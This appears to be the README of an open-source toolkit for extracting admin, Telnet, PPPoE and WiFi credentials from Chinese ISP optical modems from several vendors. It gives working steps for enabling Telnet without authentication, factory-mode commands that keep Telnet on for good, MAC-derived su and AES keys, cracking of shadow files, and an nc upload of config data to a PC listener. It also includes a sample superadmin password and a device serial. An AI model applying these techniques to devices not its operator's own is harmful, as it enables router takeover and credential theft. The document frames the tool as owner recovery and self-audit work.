# ung220z-tool

光猫（ONT）凭据自查工具箱：**UNG220Z 一键提取**，另含多厂商适配包 `ontkit`
（中兴 / 烽火 / 华为 / 九联），以及固件指纹识别与分家族排障建议。

支持机型与验证状态见 [机型兼容性](#机型兼容性)，其中只有 UNG220Z 经过真机验证。

> ⚠️ 仅用于**你自己的设备**，用于找回自己忘记的管理密码、迁移宽带配置或安全自查。
> 未经授权对他人设备使用属于违法行为，作者不承担任何责任。

## 背景

这类光猫的 Web 管理页基于 `.gch` CGI 框架，登录口令由 TR-069 定期轮换，普通用户拿到的密码往往几天就失效。本工具走 Telnet 通道，直接读取设备配置库，拿到**当下有效**的全部凭据。

## 运行方式

| 平台 | 方式 |
|---|---|
| Windows | 双击 `dist/windows/run.bat`；或运行 `dist/windows/build_exe.bat` 打包成 exe |
| Arch / LainOS | `dist/linux/run.sh`（会自动检查 python 与 openssl） |
| Linux / macOS | `python3 ung220z.py`，或 `dist/linux/run.sh` |
| Android | 用 Termux 直接跑（见 `dist/android/README.md`）；或按 Chaquopy 方案自行打包 APK |

打包说明：PyInstaller 不能跨平台编译，所以没有现成的 `.exe` 提交在仓库里；
`build_exe.bat` 需要在 Windows 上执行一次，产物是 `dist\ung220z.exe`。

## 目录结构

```
ung220z.py          # 主脚本：自动识别家族 + 分发
dist/               # 打包产物
├── windows/        #   run.bat / build_exe.bat / 说明
└── android/        #   Termux 与 Chaquopy 方案说明
ontkit/             # 多厂商适配包
├── cli.py          #   probe / zte / huawei 三个子命令
├── zte_factory.py  #   中兴 webFac 工厂模式（AES-ECB 协议）
├── zte_web.py      #   中兴 .gch 登录、配置解密、凭据提取
├── huawei.py       #   华为 ssmp 登录、开 Telnet（实验性）
└── core.py         #   HTTP 会话 + Telnet 客户端
models/             # 按型号的入口脚本（自动补默认端口）
├── ung853h.py  h3_2.py  g7615.py  hs8145x6.py  b866l1.py
```

## 一条命令搞定：自动识别 + 分发

现在只需要跑 `ung220z.py`，它会先探测固件家族，再调用对应引擎：

```bash
python3 ung220z.py
```

```
① 光猫地址 [192.168.1.1]:
[..] DATA   设备家族 → zte（中兴 .gch 框架）
[..] INFO   使用中兴 .gch 引擎
② 用户名 [user]:
③ 密码（输入时不显示）
```

| 识别结果 | 走的引擎 | 需要输入 |
|---|---|---|
| `zte` | `telnet.gch` → Telnet → `sidbg` 解密 | 用户名 + 密码 |
| `fiberhome` | `telnetenable.cgi?key=<MAC>` → `admin/Fh@<MAC后6位>` | MAC |
| `fiberhome_cu` | 烽火联通 CU 平台 `/cgi-bin/ajax`（只读，issue #46） | 用户名 + 密码 |
| `fiberhome_pro` | 烽火 Pro 平台 `/fh_tool/api`（MAC 派生 AES，读超管口令） | MAC |
| `tewa` | 天邑 TEWA / 移动 HGS（`/getObjs`，需浏览器 token） | `--token` |
| `scty` | 天邑 SCTY 电信博通（`entelnet` → su → psi → 超管口令） | 无（自动） |
| `huawei` | 探测 `/` 与 `/cu.html` → 按账号类型登录；`--audit` 只读枚举菜单 | 用户名 + 密码（默认不猜口令） |
| `hsan` | HSAN webcmcc 引擎（DH 会话密钥） | 无 |
| `unknown` | **不处理** | — |

识别不出家族时直接退出（退出码 9）：

```
[..] DATA   设备家族 → unknown（未匹配已知框架）
[..] WARN   目前不支持该设备：未识别出固件家族
[..] HINT   进一步定位：python3 -m ontkit probe -H 192.168.1.1
```

## 工作流程

```
用户输入账号密码
   ↓
拼出 http://<ip>/usr=<user>&psw=<pass>&cmd=1&telnet.gch 并打开浏览器（同时脚本直连兜底）
   ↓
Telnet 登录 → root shell
   ↓
sidbg 1 DB decry /userconfig/cfg/db_user_cfg.xml 解密配置
   ↓
提取 Web 账号 / Telnet 口令 / PPPoE / WiFi 密钥 / root 口令
   ↓
打印凭据表 + 落盘日志
```

## 用法

```bash
python3 ung220z.py
```

会依次询问：

```
※ 用户名和密码通常印在光猫【背面贴纸】上（S/N 标签）
  形如「用户名：user   密码：xxxxxxxx」，把光猫翻过来就能看到

① 光猫地址 [192.168.1.1]:
② 用户名 [user]:
③ 密码（输入时不显示）
   密码:
```

也可以全部走命令行：

```bash
python3 ung220z.py -i 192.168.1.1 -u user -p '你的密码'
python3 ung220z.py -i 192.168.1.1 -u user -p '你的密码' --no-browser
```

### 常用参数

| 参数 | 说明 |
|---|---|
| `-i, --ip` | 光猫地址，默认 `192.168.1.1` |
| `-u, --user` | 登录用户名，默认 `user` |
| `-p, --password` | 登录密码，不填则交互输入 |
| `--telnet-user` | Telnet 用户名，默认 `CMCCAdmin` |
| `--telnet-password` | Telnet 口令（部分机型与 Web 口令不同） |
| `--no-browser` | 不调用浏览器，纯 HTTP 请求 |
| `--unlock` | Web 被会话锁占住时重启 httpd 解锁 |
| `--no-release` | 不尝试释放残留 Web 会话 |
| `--telnet-port` | Telnet 端口，默认 23 |
| `--timeout` | 网络超时秒数，默认 8 |

## 输出示例

```
[22:15:00] INFO   会话开始  目标=192.168.1.1  账户=user
[22:15:00] HTTP   已发送给浏览器: http://192.168.1.1/usr=user&psw=***&cmd=1&telnet.gch
[22:15:00] HTTP   telnet.gch → TelnetSet Success!
[22:15:00] PROBE  nc -zv 192.168.1.1 23 → succeeded
[22:15:01] AUTH   Telnet CMCCAdmin / ****** → 登录成功（root）
[22:15:02] SHELL  sidbg 1 DB decry /userconfig/cfg/db_user_cfg.xml → /tmp/debug-decry-cfg
[22:15:03] DATA   DevAuthInfo  CMCCAdmin  / ******  Level=1
[22:15:04] CRACK  MATCH: ******  (/etc/shadow)
```

最后输出凭据汇总表，并写入 `ung220z_<时间戳>.log`。

## 依赖

- Python 3.8+
- 标准库即可，无需 pip 安装
- 设备已开启 Telnet（脚本会自动通过 `telnet.gch` 尝试开启）

> `ontkit fiberhome-pro`（烽火 Pro 平台）以前要 `cryptography` 才能做 AES，
> 缺包时 `probe` 会把这类设备误判成「未匹配到已知框架」。现在改成
> `ontkit/aes.py` 里的纯标准库 AES-128-CBC，装了 `cryptography` 也只是快一点。

## 原理说明

| 环节 | 说明 |
|---|---|
| 开 Telnet | `GET /usr=<user>&psw=<pass>&cmd=1&telnet.gch`，返回 `TelnetSet Success!` 即成功 |
| Web 登录 | 密码前端只做 base64，`Frm_Logintoken` 每次响应递增，必须回填实时值 |
| 配置解密 | `sidbg 1 DB decry` 无口令即可解密，得到明文 XML |
| root 口令 | `/etc/shadow` 中为 SHA-256 crypt，工具会用常见出厂口令比对 |

## 多厂商支持（ontkit）

主脚本只针对九联 `.gch` 体系。遇到其他固件时用 `ontkit`：

```bash
# 先识别固件家族
python3 -m ontkit probe -H 192.168.1.1

# 中兴系（G7615 / UNG853H / 吉比特等）：走 webFac 工厂模式开 Telnet
python3 -m ontkit zte -H 192.168.1.1 -p 8080 --mode factory --enable-telnet

# 华为系（HS8145X6 / B866-L1 / WO-37 等）
# 普通账号走 /，超管走 /cu.html；--audit 只读枚举登录后的菜单，不改设置
python3 -m ontkit huawei -H 192.168.1.1 -u user -P '贴纸密码' --audit

# 天邑 SCTY 电信博通（TEWA-768G / 708E 等，8080 ty_httpd + /data/psi）
# 先用 probe 确认；流程会开 Telnet、su 提权、导出 psi、解 LZW，并回 8080 验证
python3 -m ontkit scty -H 192.168.1.1 --json

# 烽火 Pro 平台（HG5585F-C 等，/fh_api + 未认证 /fh_tool/api）
# 用 MAC 派生 AES 密钥读超管口令（默认只读；--enable-telnet 才会动 Telnet）
python3 -m ontkit fiberhome-pro -H 192.168.1.1 -m AA:BB:CC:DD:EE:FF
```

天邑 768G 的 `scty` 引擎要点：`GET /entelnet.cgi` 免登录开 Telnet →
`telnetadmin` 单次登录 → 读 `/sys/class/net/br0/address` 得 MAC → 按 MAC
派生 3 个 `su` 候选（失败间隔 `--su-wait`，默认 60 秒；3 次错锁 60 秒，与
Telnet 登录共用计数）→ 读 `/data/psi` → 反向 `nc`（或 `curl` 上传）导出并
校验大小/MD5 → LZW 解码 → 取 `X_CT-COM_TeleComAccount/Password` → 回 8080
用 `telecomadmin` 登录并打开 `MU_User_Management.html` 验证（>1000 字节且含
`telecomadmin`）。**80 端口 LuCI 写死只认 `useradmin`，不要在 80 上验证超管**。
参数：`--http-port 8080`、`--export auto|nc|curl`、`--pc-ip`、`--listen-port 9001`、
`--su-wait 60`、`--keep-telnet`（默认收尾 `/distelnet.cgi` 关闭）、`--no-verify`、
`--json`（stdout 仅 JSON）。退出码：`0` 成功 / `2` 8080 不可达 / `3` Telnet 阶段失败 /
`4` su 或口令验证失败 / `5` psi 导出或解码失败。结果含明文凭据，注意 `0600` 保存。

收尾关闭 Telnet 时会重探 TCP 端口确认真的关掉，不会只看 `/distelnet.cgi` 的 HTTP 码；
若端口仍开放会打印明确警告。su 候选只收录了公开参考实现 5 张表的前 3 张（CT1–CT3，
20,000 个随机 MAC 对拍一致）；命中第 4/5 张表的机型会在 su 阶段失败。

按型号直接跑：

```bash
python3 models/g7615.py    -H 192.168.1.1 --mode factory
python3 models/ung853h.py  -H 192.168.1.1 -u user -P '贴纸密码' --extract
python3 models/hg6201t.py  -H 192.168.1.1 -u useradmin -P '普通用户密码'
python3 models/tewa768g.py -H 192.168.1.1

python3 models/hg5585f_c.py -H 192.168.1.1 -m AA:BB:CC:DD:EE:FF
python3 models/fh_pro.py      -H 192.168.1.1        # 烽火 Pro 平台通用入口
```

各型号的验证状态见 [ontkit/README.md](ontkit/README.md)：webFac 协议按公开实现移植并已自测，
其余型号未经真机验证。

## 排障

### `telnet.gch` 返回 404

说明该固件没有这个接口，**不是九联/吉比特的 `.gch` 体系**，本脚本的开启方式不适用。
脚本会打印设备指纹（`Server` 头 + 页面标题）帮助判断。下一步：

```bash
python3 -m ontkit probe -H 192.168.1.1          # 识别固件家族
python3 -m ontkit zte   -H 192.168.1.1 -p 8080  # 中兴系（webFac 工厂模式）
python3 -m ontkit huawei -H 192.168.1.1 -u user -P '贴纸密码' --audit  # 华为系（ssmp）
```

### `telnet.gch` 成功但 23 端口未监听

- 设备可能在 Web 后台把 Telnet 服务关闭了，只留了开关接口
- 也可能需要几秒才起监听，等一下重试

### Telnet 能连上但登录被拒

Telnet 与 Web 是**两套账号库**。脚本会依次尝试：

1. 你填的 Web 账号（如 `useradmin`）
2. `CMCCAdmin` + 同一口令
3. `--telnet-password` 指定值
4. Web 侧侦察：`manager_aduser_conf_t.gch&IF_INDEX=0` 读管理员行 → 用其口令登录 → `tele_sec_tserver_t.gch` 取 `TS_UPwd`
5. 出厂默认组合

也可以手动在浏览器（已登录状态）打开：

```
http://<光猫IP>/getpage.gch?pid=1002&nextpage=tele_sec_tserver_t.gch
```

页面源码里 `TS_UName` / `TS_UPwd` 就是 Telnet 账号密码。

### 登录失败次数超限

设备通常 3 次失败进入延时校验，**停止重试**，静默等待 10~30 分钟。

## 华为 / 联通定制版：`/cu.html`

issue #18 对联通 WO-27s（EchoLife HG8321R，V3R016C10S138）的实测结论：

| 事实 | 说明 |
|---|---|
| 两个登录页 | `/` 是「用户账户」，`/cu.html` 是「管理员账户」 |
| `当前用户不允许登录` | **不是口令错误**，是账号不允许从这个入口登录 |
| 联通默认超管 | `CUAdmin / CUAdmin`，在 `/cu.html` 上 |
| 登录算法 | POST `/asp/GetRandCount.asp` 取 token → `PassWord=base64(明文)` + 字段 `x.X_HW_Token` → 提交 `/login.cgi` |
| 成败判定 | `login.cgi` 成功/失败都可能返回同一个 `Waiting...` 跳转页（530 字节），**必须看受保护页是否可读** |
| 管理员改密 | 该固件 Web 层没有入口，只能装维/TR-069 下发 |

脚本已按这些结论实现：先探测 `/cu.html` 与 `/` 的页面文案决定入口，
把「当前用户不允许登录」单独识别为入口错误（不计入失败次数），
并用 `/CtcApp/preindex.asp` 是否可读来判断登录是否真的成功。

**兜底**：若超管口令已被改、设备又未注册，可用普通账号在
`管理 → 设备管理 → 恢复默认配置` 复位（约 65 秒重启，私有配置丢失、Telnet 关闭）。

## 中兴系固化 Telnet（以 G7611V2 为例）

恩山 G7611V2 实测（广西移动，`V3.0.6P2T1`）的完整命令集，已内置到
`ontkit zte --enable-telnet`：

```
sendcmd 1 DB set TelnetCfg 0 Lan_Enable 1
sendcmd 1 DB set TelnetCfg 0 TSLan_UName <用户>
sendcmd 1 DB set TelnetCfg 0 TSLan_UPwd  <口令>
sendcmd 1 DB set TelnetCfg 0 Max_Con_Num 99
sendcmd 1 DB set TelnetCfg 0 ExitTime 999999
sendcmd 1 DB set TelnetCfg 0 CloseServerTime 9999999
sendcmd 1 DB set TelnetCfg 0 Lan_EnableAfterOlt 1
sendcmd 1 DB set TelnetCfg 0 InitSecLvl 3
sendcmd 1 DB save
```

```bash
python3 models/g7611v2.py -H 192.168.1.1 --mode factory --enable-telnet
```

只设 `Lan_Enable` 是不够的——`ExitTime` / `CloseServerTime` / `Lan_EnableAfterOlt`
不设，重启或 OLT 下发后 Telnet 又会被关掉。

改超管账号（会改变设备凭据，先记录原值）：

```bash
python3 models/g7611v2.py -H 192.168.1.1 --mode factory --set-admin 'CMCCAdmin:aDm8H%MdA'
```

对应 `sendcmd 1 DB set DevAuthInfo 0 User/Pass` + `sendcmd 1 DB save`。

## 安全说明

本工具会在你的设备上执行命令，因此对输入和网络行为做了几处约束：

| 风险 | 处理 |
|---|---|
| 拼进设备 shell 的参数（Telnet 用户名/口令、`--set-admin`）被注入 `; & \| $ ` 等字符 | 只接受 `[A-Za-z0-9._%#@!^*()+=-]`，长度 1~64，不符直接报错 |
| 设备返回 302 指向第三方，把 URL 里的口令带出去 | 只允许同主机重定向，跨主机直接拦截并告警 |
| 日志文件含明文口令 | 以 `0600` 创建；`.gitignore` 排除 `*.log` |
| 设备上残留解密后的配置 | `finally` 中 `rm -f /tmp/debug-decry-cfg` |
| 反复试错被锁账号 | 华为/中兴登录尝试上限 3 次，超限即停 |

已知但不处理：`--set-admin` 会修改设备凭据且不可回滚，属于使用者主动行为；`crack_root`
会调用 `openssl passwd`，口令短暂出现在进程参数里（本机 root 可见）。

## 社区反馈（2026-12 汇总）

**跑通了的（社区实测，未由维护者复现）**

| 机型 | 报告 | 关键点 |
|---|---|---|
| 九联 UNG300Z | [#62](https://github.com/Hut-hzf/ung220z-tool/issues/62) | 四川移动，`ung220z.py` 主流程一次跑通；`:80` 是 `.gch`，`:8080` 的 `/webFac` 才是工厂口 |
| 吉比特/中兴 H5-9 | [#48](https://github.com/Hut-hzf/ung220z-tool/issues/48) | 广东移动 V32.AA1.04，未改代码直接跑通；配置约 498 KB，Telnet 传输截断（PR #45 已修） |
| TEWA-7100A | [#51](https://github.com/Hut-hzf/ung220z-tool/issues/51) | 已实现（v1.5）：`getObjs/setObjs` 取 Telnet 凭据 → 开 Telnet → 读 `lastgood.xml`；**登录接口未公开，需浏览器 token** |
| 华为 HN8341N-C（WO-27） | [#39](https://github.com/Hut-hzf/ung220z-tool/issues/39) | 断光纤重置后用默认 `CUAdmin` 登 `/cu.html` 完成改桥接（经验贴，不是取密） |

**已知受阻的（附原因，欢迎继续补日志）**

| 机型 | Issue | 卡在哪 |
|---|---|---|
| ZXHN F7615UV3b-G-C | [#71](https://github.com/Hut-hzf/ung220z-tool/issues/71) | 已实现 SHA256 登录与提示（v1.4）；设备已注册，动态超密导致工厂认证仍 401 |
| ZXHN F610EV9 | [#70](https://github.com/Hut-hzf/ung220z-tool/issues/70) | 80/8080 都是天翼 LuCI 跳转壳，无 `.gch`、无 `webFac`，probe 判 `unknown` |
| 华为 HN8141N | [#64](https://github.com/Hut-hzf/ung220z-tool/issues/64) | 已实现登录与 probe 修正（v1.4）；普通账号无 Telnet 开关 |
| T65G | [#50](https://github.com/Hut-hzf/ung220z-tool/issues/50) | `telnet.gch` 404；webFac 握手通过但 `FactoryMode.gch` 恒空 |
| ZXHN G7611V2 | [#56](https://github.com/Hut-hzf/ung220z-tool/issues/56) | V3.0.6P2T2：已知超密，走工厂模式固化 Telnet 仍失败 |
| HN8346X6.C1 | [#76](https://github.com/Hut-hzf/ung220z-tool/issues/76) | 华为设备，probe 未命中 ssmp 特征 |
| 烽火 HG6142A-C | [#46](https://github.com/Hut-hzf/ung220z-tool/issues/46) | 已实现只读 CU 后端（v1.4）；超管口令接口仍未找到 |

ZXHN F7005MV3（[#72](https://github.com/Hut-hzf/ung220z-tool/issues/72) / [#54](https://github.com/Hut-hzf/ung220z-tool/issues/54)）、
SK-D740（[#41](https://github.com/Hut-hzf/ung220z-tool/issues/41)）、F4000C（[#68](https://github.com/Hut-hzf/ung220z-tool/issues/68)）、
F1855V2（[#69](https://github.com/Hut-hzf/ung220z-tool/issues/69)）、TEWA-272G（[#75](https://github.com/Hut-hzf/ung220z-tool/issues/75)）
等也报失败，目前均未适配。

## 修复记录

### 本地二开：烽火 Pro 平台免依赖化 + MAC 自动发现（联通定制智能网关，真机验证）

| 机型 / 问题 | 实现 |
|---|---|
| 中国联通智能网关（烽火 Pro 平台，联通定制） | `probe` 与 `detect_family` 实测：首页 `title=中国联通智能网关`，`GET /fh_api/tmp/FHNCAPIS?ajaxmethod=get_refresh_sessionid` 免认证返回 `{"sessionid": "..."}`，据此判定 `fiberhome_pro`；`/cgi-bin/ajax`、`/webFac` 均 403（**不是** `/cgi-bin/ajax` 后端），8080 未监听，`/fh_api/long/FHNCAPIS` 恒回 204 |
| `ontkit fiberhome-pro` 缺 `cryptography` 时被误判成 unknown | 新增 `ontkit/aes.py`：纯标准库 AES-128-CBC + PKCS7（向量取自 FIPS-197 附录 C）；`fiberhome_pro` 有 `cryptography` 就用它、没有就退回纯 Python，两条路输出逐字节一致（`tests/test_aes.py`）。探测阶段的 `except Exception: pass` 也改成分别提示「缺少依赖」与 DEBUG 日志，不再把缺包伪装成「设备不支持」 |
| 烽火 Pro 平台每次都要手抄背签 MAC | 新增 `discover_mac()`：从本机邻居表（`ip neigh` / `arp -n` / Windows `arp -a`、`ipconfig /arp`）读设备 MAC，设备同网段时不用再翻背签；`mac_candidates()` 再补 ±1 两个候选——标签 MAC 与 br0 常差 1，给错一个就解不开密钥（换对会在日志里说明实际用了哪个） |

实测设备：PC 在 `192.168.31.x` → OpenWrt `192.168.31.1` → `192.168.10.1` → 光猫 `192.168.1.1`，
光猫不在本机网段，邻居表里读不到 MAC，仍需背签或 `-m` 指定。

真机结果（上海联通定制智能网关，`CH_CU/Shanghai`，固件 `V03.00.M0000`、
硬件 `WKE2.094.906`、SN `01FFFFFFFF010FFF25F0ABF34DC4A054`）：

```
$ python3 -m ontkit fiberhome-pro -H 192.168.1.1 -m F0:AB:F3:4D:C4:A0
[21:50:54] DATA   设备 ?  V03.00.M0000  HW WKE2.094.906  SN 01FFFFFFFF010FFF25F0ABF34DC4A054  CH_CU/Shanghai
[21:50:54] DATA   GetTelnetInfo  info4=PRiXkKRcR@$yiQD!
[21:50:54] DATA   超管账号：CUAdmin  密码：CUAdmin62487337
```

背签 MAC 一次命中（SN 里就带着同一段 `F0ABF34DC4A0`），±1 回退没有触发；
`--enable-telnet` 也验过：`TelnetEnable(1)` → `result=0`（23 真的监听了），
读完 `TelnetEnable(0)` 复位，事后另用端口探测确认 23 仍是关闭状态。

### 本地二开：天邑 SCTY 电信博通（TEWA-768G / 708E，待真机验证）

| 机型 / 问题 | 实现 |
|---|---|
| 天邑 TEWA-768G（电信 SCTY / Broadcom，ty_httpd 8080 + `/data/psi`） | 新增 `ontkit/scty.py` + `ontkit scty` + `models/tewa768g.py`：`GET /entelnet.cgi` 开 Telnet → 单次 `telnetadmin/telnetadmin` 登录 → 读 `/sys/class/net/br0/address`（回退 `eth0`）→ MAC 派生 3 个 `su` 候选（CT1→CT2→CT3，失败间隔 `--su-wait` 默认 60s，不做多口令轮试）→ `/data/psi` 反向上传（PC 监听 9001 + 设备 `nc <pc> 9001 < /data/psi`；或设备 `curl --data-binary`，自动回退）→ `wc -c` + `md5sum` 校验 → LZW（offset 60、MSB-first、9→16bit、early change）→ XML 实体还原 → `X_CT-COM_TeleComAccount/Password` → 8080 登录验证（GET 768G / POST 708E 自动适配，超管独占页 `MU_User_Management.html` >1000B 且含 `telecomadmin`）。默认收尾 `/distelnet.cgi` 关闭 Telnet。`probe` 识别 `scty`；`--json` 输出机器可读结果（日志走 stderr）；新增 `tests/test_scty.py`（SU 向量、LZW 往返、XML 实体、GET/POST 登录判定） |

平台依据：恩山 TEWA-768G 实测帖（tid=8500508）及作者附带 C# 工具 v1/v3 源码
（`tewa_superpw_csharp`：v1 走 bind mount + FTP 拉 psi；v3 改直读 + 反向 nc，并修正
708E 的 8080 登录为 POST、成功判据为 `logout`/`welcome`）。**本实现尚未真机复现**；
`probe` 的 scty 页面特征（8080 根页含 `login.cgi`/`ty_httpd` 等）也需实机确认。

### 本地二开：烽火 HG5585F-C（上海联通，Pro 平台，已真机验证）

| 机型 / 问题 | 实现 |
|---|---|
| 烽火 HG5585F-C（上海联通，V03.00.M0000，硬件 WKE2.094.906） | 新增 `ontkit/fiberhome_pro.py` + `ontkit fiberhome-pro` + `models/hg5585f_c.py`：`GET /fh_api/tmp/FHNCAPIS?ajaxmethod=get_refresh_sessionid` 免认证探测（probe / detect_family）；`POST /fh_tool/api` 用 MAC 派生 key/iv（`sha256(MAC)` 摘要按 `2i+2` / `3i+3` 抽 16 个 ASCII 字符）做 AES-128-CBC，`GetDevInfo` / `GetAdminAccount` / `GetTelnetInfo` 只读，`--enable-telnet` 才调 `TelnetEnable`（默认读完恢复 `telnet=0`）。实测（上海联通 HG5585F-C）：80 端口可用、8080 未监听，`GetAdminAccount` 返回 `adminname` / `adminpwd`；`/cgi-bin/ajax` 与 `web_get_brmad` 均 403，MAC 需由 `-m` 提供。新增 `tests/test_fiberhome_pro.py` |

### v1.5（2026-12 天邑 TEWA / 移动 HGS）

| 机型 / 问题 | 实现 |
|---|---|
| 天邑 TEWA-7100A（issue #51，移动 COGI.V1.0.0） | 新增 `ontkit/tewa.py` + `ontkit tewa` 子命令：`GET /getLogStatus` 探测、`POST /getObjs` 读 `X_CMCC_ServiceManage`（Telnet 用户名/口令）、`POST /setObjs` 按需开 Telnet（默认读完恢复 `TelnetEnable=0`）、Telnet 上 `grep -E 'aucTeleAccount(Name|Password)' /config/work/lastgood.xml` 取超管口令；probe / detect_family 可识别；新增 `models/tewa7100a.py` |

⚠️ **登录接口未公开**：TEWA/HGS 的 Web 登录请求没有出现在任何公开资料里，本工具不自动登录；
需要先在浏览器用贴纸账号登录，再把 Cookie 里的 `token` 传给 `--token`（或环境变量 `TEWA_TOKEN`）。
接口字段依据 issue #51 与 52pojie 的 TEWA-7560B 帖子，**未在真机复现**。

### v1.4（2026-12 新机型开发）

| 机型 / 问题 | 实现 |
|---|---|
| 华为 e8-c（HN8141N，issue #64） | `login.cgi` 按登录页补 `SubmitType=Login` Cookie；已登录判定加 `/CustomApp/index.asp`；probe 在「80 LuCI + 8080」时用 `GetRandCount.asp` 的 hex token 判华为；`telnet_shell` 端口未开不再裸抛异常；新增 `models/hn8141n.py`（默认 8080） |
| 烽火联通 CU 平台（HG6142A-C，issue #46） | 新增 `ontkit/fiberhome_cu.py`：`get_login_user` 取 sessionid、`do_login` 用 `sha256(明文)`、`get_username` 读超管账号名、`get_allwan_info` 读 WAN 账号；probe / detect_family 可识别；新增命令 `ontkit fiberhome-cu` 与 `models/hg6142a_c.py` |
| 中兴 SHA256 登录（F7615UV3b-G-C，issue #71） | `zte_web` 识别 `sha256.min.js` / `UserRandomNum` / `Frm_Loginchecktoken`，按 `sha256(明文+随机数)` 登录；主脚本识别到该页面时明确提示旧流程与 `telnet.gch` 可能失效 |

| 星网锐捷 SG350HXV3 等被误判为 HSAN（issue #66） | `probe` 与 `detect_family` 不再仅凭页面出现 `boaform`/`webcmcc` 字样下结论，改用 `web_gen_dh_key.cgi` 是否返回十六进制 `auc_private` 反校验；不命中则继续按其它特征判断 |

⚠️ 以上内容只做到**报告里给出的能确认的部分**：HN8141N 仅登录、HG6142A-C 仅只读、F7615UV3b-G-C 仅登录与提示；SG350HXV3 只修正了误判，机型本身仍未适配。均未在真机复现。

### v1.3（2026-12 合并社区 PR）

| 问题 | 修复 | 提交者 |
|---|---|---|
| Telnet 读大配置被截断（>160 KB 随机缺段） | 读空内核缓冲区 + 只认独占一行的 marker；限制单次读总时长 | [@zyzy811](https://github.com/zyzy811) PR [#45](https://github.com/Hut-hzf/ung220z-tool/pull/45) |
| 解密文件不存在时仍判成功 | `ls` 的 stderr 也落在 pty 上，改 `test -s ... \&\& echo __OK__` | [@CJstate](https://github.com/CJstate) PR [#61](https://github.com/Hut-hzf/ung220z-tool/pull/61) |
| 烽火 HG6145D1 判 unknown | 管理口实为 80，`telnetenable.cgi` 的 key 用 br0 MAC（标签 MAC+1），Web 登录走 `/cgi-bin/ajax` | [@Postroggy](https://github.com/Postroggy) PR [#49](https://github.com/Hut-hzf/ung220z-tool/pull/49) |
| 华为 WO-37 登录失败 / 默认口令触发锁定 | 登录入口按账号类型选；`x.X_HW_Token` 是 40 位十六进制；默认口令表改为显式 `--try-defaults`；新增只读 `--audit` | [@zengyee](https://github.com/zengyee) PR [#59](https://github.com/Hut-hzf/ung220z-tool/pull/59) |
| 烽火 HG6201T 无支持 | `imagefileupdate.cgi` U 盘备份 → FTP 下载 → tar/Base64 取超管与 Telnet 口令 | [@Steve5wutongyu6](https://github.com/Steve5wutongyu6) PR [#73](https://github.com/Hut-hzf/ung220z-tool/pull/73) |

### v1.2

| 问题 | 修复 |
|---|---|
| 口令含 `%` 时 URL 被当成非法转义，服务器返回 400 | 检测 `% & # ? + 空格`，优先发送百分号编码版（`aDm8H%MdA` → `aDm8H%25MdA`） |
| 缺少烽火（FiberHome）支持 | 新增 `ontkit fiberhome` + `models/hg6042a1.py`，用 MAC 开 Telnet 并读 `show admin_pwd` |

### v1.1（合并社区反馈）

| 问题 | 影响 | 修复 |
|---|---|---|
| `ls` 的 stderr 也落在 pty 上 | 解密失败被判成功，最后打印一张空凭据表 | 改用 `test -s && echo __OK__` 判定 |
| `sed` 区间在单行 XML 上失效 | 所有表混在一起，PPPoE/WiFi 被当成 Web 账号 | 新增 `Cfg` 类，整份 `cat` 一次后本地按 `<Tbl>` 切表（顺带把 6 次往返压成 1 次） |
| Web 页为 GBK 时解码失败 | `其他用户` 匹配不到，`--unlock` 形同虚设 | `_decode` 优先取响应头 charset，再 utf-8→gbk→gb18030 回退 |
| 无 try/finally | 断线时裸 traceback，设备上残留明文配置 | `finally` 中 `rm -f /tmp/debug-decry-cfg`、关闭 Telnet 与日志；日志文件 0600 |
| 口令 `.strip()` | 首尾空格是口令一部分时被改坏 | 改为 `rstrip("\r\n")` |
| URL 明文写日志 | 口令泄漏到日志文件 | 日志中 `psw=***` |
| 固定 marker `__X__` | 配置内容恰好包含该串时输出被截断 | 每次随机 marker |
| `IAC IAC` 未处理 | 吃掉一个 0xFF 字节 | 按 telnet 规范输出字面量 |
| 缺 openssl 时静默 | root 比对无声失败 | 明确提示 |

退出码语义：`0` 成功 / `1` 参数或异常 / `2` 网关不可达 / `3` Telnet 端口未开 / `4` 登录失败 / `5` 配置解密失败 / `130` 用户中断。

## 致谢

这个工具的可靠性，很大程度上来自各位使用者愿意花时间把失败日志贴出来。
感谢每一位提交 issue、PR 的朋友：

**代码贡献**

- **蓝色大肥鱼**（GitHub [@yitan-xini](https://github.com/yitan-xini) 代为整理提交）——
  发现并修复了三处会导致「静默假失败」的关键缺陷：解密校验拿到 `ls` 的 stderr 就判成功、
  单行 XML 下 `sed` 区间失效导致串表、GBK 页面让会话锁检测永远失效。
  同时补上了异常清理、口令边界处理、日志脱敏等改进。原始补丁见
  [PR #6](https://github.com/Hut-hzf/ung220z-tool/pull/6)。

- [@zyzy811](https://github.com/zyzy811) —— PR [#45](https://github.com/Hut-hzf/ung220z-tool/pull/45)：
  修复 Telnet 读取大配置时的截断（#48 里 498 KB 配置只到 160 KB 就是它），并补上读循环超时上限。
- [@CJstate](https://github.com/CJstate) —— PR [#61](https://github.com/Hut-hzf/ung220z-tool/pull/61)：
  解密文件缺失时不再误判成功，附离线自测。
- [@Postroggy](https://github.com/Postroggy) —— PR [#49](https://github.com/Hut-hzf/ung220z-tool/pull/49)：
  支持烽火 HG6145D1（80 端口、br0 MAC），并修正 probe 把烽火误判成中兴的问题。
- [@zengyee](https://github.com/zengyee) —— PR [#59](https://github.com/Hut-hzf/ung220z-tool/pull/59)：
  修正华为 WO-37 的登录流程（入口选择、40 位十六进制 token、Cookie 校验），并新增只读 `--audit`。
- [@Steve5wutongyu6](https://github.com/Steve5wutongyu6) —— PR [#73](https://github.com/Hut-hzf/ung220z-tool/pull/73)：
  新增烽火 HG6201T 支持（U 盘备份 → FTP 下载 → 取超管与 Telnet 口令）。

**问题反馈**

- [@elaimoe](https://github.com/elaimoe) —— [issue #51](https://github.com/Hut-hzf/ung220z-tool/issues/51)：
  分享了 TEWA-7100A 的 `/getObjs` / `/setObjs` 取 Telnet 凭据并读 `lastgood.xml` 取超管的完整路径，促成了 v1.5 的 TEWA/HGS 支持。

- [@YousCheng040727](https://github.com/YousCheng040727) —— [issue #7](https://github.com/Hut-hzf/ung220z-tool/issues/7)：
  首个报告 `telnet.gch` 返回 404 的案例，直接促成了「固件指纹识别 + 分家族建议」这组功能。
- [@jingffei](https://github.com/jingffei) —— [issue #3](https://github.com/Hut-hzf/ung220z-tool/issues/3)：
  HG6042A1 的日志里出现了 `get_factory_mode`，第一次让人看清「这是中兴工厂模式，不是 `.gch`」。
- [@Dragon307](https://github.com/Dragon307) —— issue #3：
  完整复现了「`telnet.gch` 成功但 Telnet 登录被拒」的场景，验证了 Web 与 Telnet 两套账号库的判断。
- [@kiddx01](https://github.com/kiddx01) —— issue #3：GM232（V1A0.A04.01）的 404/400 记录。
